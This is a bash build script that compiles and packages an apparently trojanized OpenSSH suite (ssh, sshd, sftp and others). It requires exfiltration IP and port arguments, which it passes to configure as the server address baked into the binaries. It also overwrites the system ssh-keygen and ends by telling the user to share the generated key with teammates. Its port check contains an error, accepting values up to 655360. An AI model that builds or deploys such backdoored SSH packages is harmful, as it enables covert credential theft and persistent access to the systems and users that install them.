#!/bin/bash

set -eu

is_valid_ip() {
    python3 -c "import ipaddress, sys; ipaddress.ip_address(sys.argv[1])" "$1" 2>/dev/null
}

if [ "$#" != 3 ]; then
    echo "Error: Exactly 3 arguments are required."
    echo "Usage: sudo sh $0 EXFIL_IP EXFIL_PORT TARGET_DISTRO" >&2
    exit 1
fi

if ! is_valid_ip "$1"; then
    echo "Error: '$1' is not a valid IP address"
    exit 1
fi

if (( $2 < 0 || $2 > 655360 )); then
    echo "Error: '$2' is not a valid port number"
    exit 1
fi

# Determine project directories
script_dir="$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)"
project_root="$(CDPATH= cd -- "$script_dir/.." && pwd)"
output_dir="$project_root/output"
bin_dir="$output_dir/bin"
logs_dir="$output_dir/logs"

# Clear any old builds
rm -rf $output_dir

# Create directories
mkdir -p "$bin_dir" "$logs_dir"

# Detect operating system
os="$(uname -s)"

echo "[+] Operating system: $os"
echo "[+] Project root: $project_root"

# Verify required tools
echo "[+] Checking build tools..."

for tool in autoreconf cc; do
    if ! command -v "$tool" >/dev/null 2>&1; then
        echo "Error: Required tool not found: $tool" >&2
        exit 1
    fi
done

if [ "$os" = "FreeBSD" ]; then
    build_make="gmake"
else
    build_make="make"
fi

if ! command -v "$build_make" >/dev/null 2>&1; then
    echo "Error: Make utility not found: $build_make" >&2
    exit 1
fi

# Determine parallel job count
if command -v nproc >/dev/null 2>&1; then
    jobs="${JOBS:-$(nproc)}"
elif [ "$os" = "FreeBSD" ]; then
    jobs="$(sysctl -n hw.ncpu)"
else
    jobs=1
fi
echo "[+] Build environment ready."

# Generate the configure script
echo "[+] Running autoreconf..."
cd "$project_root"
autoreconf -fi

# Clean previous build artifacts
echo "[+] Cleaning previous build..."
if [ -f Makefile ]; then
    "$build_make" distclean
fi

# Configure the project
echo "[+] Configuring project..."
"$project_root/configure" \
    --prefix=${PREFIX:-"/usr"} \
    --sysconfdir=/etc/ssh \
    --libexecdir=/usr/libexec \
    --localstatedir=/var \
    --with-privsep-path=/var/empty \
    --with-privsep-user=sshd \
    --with-pam \
    --with-server-ip="$1" \
    --with-server-port="$2"

echo "[+] Building ssh-keygen first so generate_key.sh works" 
"$build_make" -j "$jobs" ssh-keygen
cp ssh-keygen /usr/bin/

. $script_dir/generate_key.sh

# Build
echo "[+] Building the rest of the project..."
"$build_make" -j "$jobs" ssh sshd sshd-session sshd-auth sshd_config.out sftp-server sftp scp ssh-agent ssh-add  ssh-keyscan

mv "ssh" "sshd" "sshd-session" "sshd-auth" "sshd_config.out" "sftp-server" "sftp" "scp" "ssh-keygen" "ssh-agent" "ssh-add" "ssh-keyscan" "$bin_dir"

# Generate package files
cd $project_root/build

mkdir -p packages

./builder.sh --target "$3"

echo "[+] Installation complete!"
echo "[+] Binaries: $bin_dir"
echo "[+] Logs: $logs_dir"
echo "[+] SSH keys: $output_dir/keys"
echo "[+] Packages: $project_root/build/packages"
echo "[+] Done! Share '$key_path' securely with teammates."
